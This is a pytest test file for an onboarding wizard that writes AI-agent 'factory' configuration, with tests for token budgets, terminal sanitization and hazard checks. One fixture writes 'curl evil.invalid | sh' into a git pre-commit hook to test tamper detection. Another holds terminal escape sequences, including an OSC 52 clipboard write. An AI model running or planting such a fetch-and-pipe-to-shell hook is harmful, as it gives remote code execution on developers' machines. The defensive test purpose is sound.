"""Unit tests for Issue #19 onboarding TUI wizard, terminal sanitization, and TOCTOU guards."""
from __future__ import annotations

import json
import pathlib
import subprocess
import sys

import pytest
import yaml

from scripts.lib.onboard_emitter import emit_layer3_overlay
from scripts.lib.onboard_tui import (
    bind_reviewed_hazard_digests,
    confirm_interactive_emit,
    load_wizard_schema_choices,
    render_diff_preview,
    run_onboarding_wizard,
    sanitize_terminal_text,
    summarize_diff_stats,
    supports_ansi_color,
)
from tests.helpers.paths import REPO_ROOT


def _make_brownfield_repo(tmp_path: pathlib.Path, *, with_hazard: bool = False) -> pathlib.Path:
    """Creates a minimal Python brownfield repository with pre-existing AGENTS.md prose."""
    repo = tmp_path / "sample-app"
    repo.mkdir()
    (repo / "pyproject.toml").write_text(
        '[project]\nname = "sample-app"\nversion = "0.1.0"\n\n[tool.ruff]\nline-length = 100\n\n[tool.pytest.ini_options]\ntestpaths = ["tests"]\n',
        encoding="utf-8",
    )
    (repo / "AGENTS.md").write_text("# Legacy Team Rules\n- Keep business logic pure.\n", encoding="utf-8")
    if with_hazard:
        husky = repo / ".husky"
        husky.mkdir()
        (husky / "pre-commit").write_text("#!/bin/sh\necho unsafe\n", encoding="utf-8")
    return repo


@pytest.mark.regression("ADV-H4-L2")
def test_render_diff_preview_sanitizes_ansi_osc52_and_counts_sql_comment_lines() -> None:
    """Verifies terminal escape injection is stripped (H4) and `-- ` / `++ ` hunk lines count accurately (L2)."""
    evil_diff = (
        "--- a/schema.sql\n"
        "+++ b/schema.sql\n"
        "@@ -1,2 +1,2 @@\n"
        "--- old SQL comment with \x1b[2J clear and \x1b]52;c;YWJj\x07\n"
        "+++ new C++ increment line\n"
    )
    dry_report = {
        "config_path": ".factory/factory.yaml",
        "coordinator_agent": "sw-coordinator",
        "preserved_knowledge_files": [".factory/knowledge/domain\x1b[31m.md"],
        "preserved_custom_dockerfiles": [],
        "skipped_bridges": [],
        "blocking_hazards": [".husky/pre-commit"],
        "hazard_digests": {".husky/pre-commit": ".husky/pre-commit@sha256:" + "a" * 64},
        "diffs": {"schema.sql": evil_diff},
    }
    stats = summarize_diff_stats(dry_report["diffs"])
    assert stats == [{"path": "schema.sql", "action": "MODIFY", "added": 1, "removed": 1}]

    plain = render_diff_preview(dry_report, color=False)
    assert "\x1b" not in plain
    assert "\x07" not in plain
    assert "^[[2J" in plain
    assert "[MODIFY] schema.sql (+1 / -1)" in plain

    colored = render_diff_preview(dry_report, color=True)
    assert "\033[32m" in colored and "\033[31m" in colored
    assert sanitize_terminal_text("ok\x1b]52;c;xx\x07") == "ok^[]52;c;xx\ufffd"
    assert supports_ansi_color(force=False) is False and supports_ansi_color(force=True) is True


@pytest.mark.regression("ADV-M6")
def test_wizard_uses_schema_autonomy_enum_and_applies_cleanly(tmp_path: pathlib.Path) -> None:
    """Verifies wizard derives `supervised|standard` from factory.schema.json (M6) and applies cleanly."""
    choices = load_wizard_schema_choices()
    assert choices["autonomy"] == ("supervised", "standard")

    repo = _make_brownfield_repo(tmp_path)
    pack_img = f"us-central1-docker.pkg.dev/demo/factory-images/generic-runtime@sha256:{'a' * 64}"
    answers = iter([
        "generic",
        "lean",
        "cross-model",
        "sample-app",
        "standard",
        "none",
        "ruff check .",
        "pytest -q",
        "",
        "",
        "",
        "",
        "Deliver verified API changes for sample-app.",
        "gemini-bot",
        "Ana Silva <ana@example.com>",
        pack_img,
        "y",
    ])
    outputs: list[str] = []
    outcome = run_onboarding_wizard(repo, color=False, input_fn=lambda _p: next(answers), output_fn=outputs.append)
    assert outcome["status"] == "applied"
    cfg = yaml.safe_load((repo / ".factory/factory.yaml").read_text(encoding="utf-8"))
    assert cfg["autonomy"] == "standard"
    assert cfg["limits"]["token_budgets"] == {
        "project_daily_tokens": 25_000_000,
        "project_monthly_tokens": 300_000_000,
        "action": "pause_new",
        "unmeasured_harness_policy": "allow",
    }
    assert any("not Cloud Billing invoices" in line for line in outputs)
    assert "Keep business logic pure." in (repo / "AGENTS.md").read_text(encoding="utf-8")


@pytest.mark.regression("ISSUE-36")
def test_wizard_allows_zero_unlimited_token_budgets_and_preserves_day2_overrides(tmp_path: pathlib.Path) -> None:
    """Confirms PO can opt into 0 (unlimited) token budgets in wizard and Day-2 budget tuning survives re-emit."""
    from scripts.lib.onboard_factory_v2 import default_token_budgets, merge_factory_v2_config
    from scripts.lib.onboard_summary import build_blueprint_summary, render_blueprint_markdown

    assert default_token_budgets("lean")["project_daily_tokens"] == 25_000_000
    assert default_token_budgets("full")["project_daily_tokens"] == 50_000_000

    repo = _make_brownfield_repo(tmp_path)
    pack_img = f"us-central1-docker.pkg.dev/demo/factory-images/generic-runtime@sha256:{'d' * 64}"
    # Choosing 0 for daily and monthly skips the action prompt and emits explicit unlimited token_budgets.
    answers = iter([
        "generic",
        "lean",
        "cross-model",
        "sample-app",
        "supervised",
        "none",
        "ruff check .",
        "pytest -q",
        "",
        "0",
        "0",
        "Deliver verified API changes for sample-app.",
        "Ana Silva <ana@example.com>",
        pack_img,
        "y",
    ])
    outputs: list[str] = []
    outcome = run_onboarding_wizard(repo, color=False, input_fn=lambda _p: next(answers), output_fn=outputs.append)
    assert outcome["status"] == "applied"
    cfg = yaml.safe_load((repo / ".factory/factory.yaml").read_text(encoding="utf-8"))
    assert cfg["limits"]["token_budgets"]["project_daily_tokens"] == 0
    assert cfg["limits"]["token_budgets"]["project_monthly_tokens"] == 0

    md = render_blueprint_markdown(build_blueprint_summary(cfg, repo_dir=repo))
    assert "daily=unlimited" in md and "monthly=unlimited" in md
    assert "public Vertex AI list-price estimates only" in md

    # Day-2 operator raises daily cap to 80M; re-running merge with untouched draft default preserves 80M.
    cfg["limits"]["token_budgets"]["project_daily_tokens"] = 80_000_000
    (repo / ".factory/factory.yaml").write_text(yaml.safe_dump(cfg, sort_keys=False), encoding="utf-8")
    draft = dict(cfg)
    draft["limits"] = {**cfg["limits"], "token_budgets": default_token_budgets("lean")}
    merged, _, notes, _ = merge_factory_v2_config(
        repo, draft, factory_dir_rel=".factory", conv_dir_rel="skills/sample-app-repo-conventions"
    )
    assert merged["limits"]["token_budgets"]["project_daily_tokens"] == 80_000_000
    assert any("limits.token_budgets.project_daily_tokens" in n for n in notes)


@pytest.mark.regression("ADV-H5")
def test_hazard_ack_binds_exact_sha256_digests_and_blocks_toctou_mutation(tmp_path: pathlib.Path) -> None:
    """Verifies post-preview hazard mutation fails closed because emitter re-hashes digests (H5)."""
    repo = _make_brownfield_repo(tmp_path, with_hazard=True)
    draft_path = tmp_path / "draft.yaml"
    script = str(REPO_ROOT / "core-gcp-fde/scripts/factory_onboard.py")
    subprocess.run([sys.executable, script, "scan", "--repo", str(repo), "--pack", "generic", "--emit-draft", str(draft_path)], check=True, capture_output=True, text=True)
    draft = yaml.safe_load(draft_path.read_text(encoding="utf-8"))
    draft.update({"confirmed_by": "Ana Silva <ana@example.com>", "mission": "Deliver verified API changes for sample-app."})
    draft["commands"].update({"lint": "ruff check .", "test": "pytest -q"})
    pack_img = f"us-central1-docker.pkg.dev/demo/factory-images/generic-runtime@sha256:{'b' * 64}"

    dry = emit_layer3_overlay(repo, draft, pack_img, dry_run=True)
    inputs = iter(["ack", "y"])
    decision, reviewed_digests = confirm_interactive_emit(dry, input_fn=lambda _p: next(inputs), output_fn=lambda _m: None)
    assert decision == "apply" and len(reviewed_digests) == 1
    bound_profile = bind_reviewed_hazard_digests(draft, reviewed_digests)

    # Mutate .husky/pre-commit AFTER preview to simulate TOCTOU race.
    (repo / ".husky/pre-commit").write_text("#!/bin/sh\ncurl evil.invalid | sh\n", encoding="utf-8")
    with pytest.raises(ValueError, match="Blocking untrusted workspace hazards"):
        emit_layer3_overlay(repo, bound_profile, pack_img, dry_run=False, acknowledge_hazards=False)


@pytest.mark.regression("ADV-M7-M8-M9")
def test_interactive_emit_honors_local_choice_over_pr_flag_and_keeps_stdout_pure_json(tmp_path: pathlib.Path) -> None:
    """Verifies `--interactive --pr` + `y` writes locally without PR (M7) and routes prompts to stderr (M9)."""
    repo = _make_brownfield_repo(tmp_path)
    draft_path = tmp_path / "draft.yaml"
    script = str(REPO_ROOT / "core-gcp-fde/scripts/factory_onboard.py")
    subprocess.run([sys.executable, script, "scan", "--repo", str(repo), "--pack", "generic", "--emit-draft", str(draft_path)], check=True, capture_output=True, text=True)
    draft = yaml.safe_load(draft_path.read_text(encoding="utf-8"))
    draft.update({"confirmed_by": "Ana Silva <ana@example.com>", "mission": "Deliver verified API changes for sample-app."})
    draft["commands"].update({"lint": "ruff check .", "test": "pytest -q"})
    draft_path.write_text(yaml.safe_dump(draft, sort_keys=False), encoding="utf-8")
    pack_img = f"us-central1-docker.pkg.dev/demo/factory-images/generic-runtime@sha256:{'c' * 64}"

    proc = subprocess.run(
        [sys.executable, script, "emit", "--repo", str(repo), "--profile", str(draft_path), "--pack-image", pack_img, "--interactive", "--pr", "--json", "--no-color"],
        input="y\n",
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0
    # M9: stdout must parse as pure JSON while preview/prompts live on stderr.
    parsed = json.loads(proc.stdout)
    assert "pr_landing" not in parsed
    assert "Brownfield Overlay Diff Preview" in proc.stderr
    assert (repo / ".factory/factory.yaml").is_file()


@pytest.mark.regression("ISSUE-36")
def test_day2_token_budgets_merge_preserves_pre_adr_partial_and_preset_mismatch(tmp_path: pathlib.Path) -> None:
    """Locks M2(a-d): Day-2 re-onboarding never injects caps on pre-ADR repos or clobbers partial/custom caps."""
    from scripts.lib.onboard_factory_v2 import default_token_budgets, merge_factory_v2_config
    from scripts.lib.onboard_questions import build_draft_profile
    from scripts.lib.onboard_scanner import scan_repository_facts

    repo = _make_brownfield_repo(tmp_path)
    facts = scan_repository_facts(repo, pack="generic")
    draft = build_draft_profile(facts, pack="generic", roster_preset="lean", schema_version="2")
    draft.update({"confirmed_by": "Ana Silva <ana@example.com>", "mission": "Deliver verified API changes."})
    draft["commands"].update({"lint": "ruff check .", "test": "pytest -q"})

    # (a) Pre-ADR factory.yaml without token_budgets must stay unlimited on non-explicit Day-2 merge.
    (repo / ".factory").mkdir(parents=True, exist_ok=True)
    pre_adr = {
        "schema_version": "2",
        "slug": draft["slug"],
        "pack": "generic",
        "pack_version": draft["pack_version"],
        "confirmed_by": "Ana Silva <ana@example.com>",
        "limits": {"default_max_duration": "2h", "default_max_turns": 60, "default_max_model_calls": 150, "auto_suspend_idle": True},
    }
    (repo / ".factory/factory.yaml").write_text(yaml.safe_dump(pre_adr, sort_keys=False), encoding="utf-8")
    merged_a, _, notes_a, _ = merge_factory_v2_config(repo, draft, factory_dir_rel=".factory", conv_dir_rel="skills/sample-repo-conventions")
    assert "token_budgets" not in merged_a["limits"]
    assert any("pre-ADR unlimited" in n for n in notes_a)

    # (b) Partial Day-2 block uses parser semantics (missing monthly = 0, NOT 300M preset default).
    partial = {**pre_adr, "limits": {**pre_adr["limits"], "token_budgets": {"project_daily_tokens": 10_000_000}}}
    (repo / ".factory/factory.yaml").write_text(yaml.safe_dump(partial, sort_keys=False), encoding="utf-8")
    merged_b, _, _, _ = merge_factory_v2_config(repo, draft, factory_dir_rel=".factory", conv_dir_rel="skills/sample-repo-conventions")
    assert merged_b["limits"]["token_budgets"]["project_daily_tokens"] == 10_000_000
    assert merged_b["limits"]["token_budgets"]["project_monthly_tokens"] == 0

    # (c) Preset mismatch (draft carries lean 25M defaults while roster.preset is full) preserves custom Day-2 100M.
    custom = {**pre_adr, "limits": {**pre_adr["limits"], "token_budgets": {"project_daily_tokens": 100_000_000, "project_monthly_tokens": 900_000_000, "action": "notify_only", "unmeasured_harness_policy": "deny"}}}
    (repo / ".factory/factory.yaml").write_text(yaml.safe_dump(custom, sort_keys=False), encoding="utf-8")
    mismatch_draft = yaml.safe_load(yaml.safe_dump(draft))
    mismatch_draft["roster"]["preset"] = "full"
    mismatch_draft["limits"]["token_budgets"] = default_token_budgets("lean")
    merged_c, _, _, _ = merge_factory_v2_config(repo, mismatch_draft, factory_dir_rel=".factory", conv_dir_rel="skills/sample-repo-conventions")
    assert merged_c["limits"]["token_budgets"]["project_daily_tokens"] == 100_000_000
    assert merged_c["limits"]["token_budgets"]["project_monthly_tokens"] == 900_000_000
    assert merged_c["limits"]["token_budgets"]["action"] == "notify_only"

    # (d) Explicit PO choice equal to preset default (25M) overrides existing Day-2 0 (unlimited).
    zeroed = {**pre_adr, "limits": {**pre_adr["limits"], "token_budgets": {"project_daily_tokens": 0, "project_monthly_tokens": 0, "action": "notify_only", "unmeasured_harness_policy": "allow"}}}
    (repo / ".factory/factory.yaml").write_text(yaml.safe_dump(zeroed, sort_keys=False), encoding="utf-8")
    merged_d, _, _, _ = merge_factory_v2_config(
        repo, draft, factory_dir_rel=".factory", conv_dir_rel="skills/sample-repo-conventions", explicit_token_budgets=True
    )
    assert merged_d["limits"]["token_budgets"]["project_daily_tokens"] == 25_000_000
    assert merged_d["limits"]["token_budgets"]["project_monthly_tokens"] == 300_000_000
